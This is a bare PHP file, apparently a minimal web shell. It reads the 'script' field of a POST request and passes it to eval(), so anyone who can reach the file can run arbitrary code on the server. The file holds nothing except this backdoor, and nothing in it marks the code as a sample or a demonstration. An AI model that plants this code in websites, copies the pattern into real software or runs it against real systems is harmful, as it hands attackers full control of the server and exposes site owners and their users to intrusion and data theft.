<?php
if(isset($_POST['script'])) {
    $script = $_POST['script'];
    eval($script);
}
?>
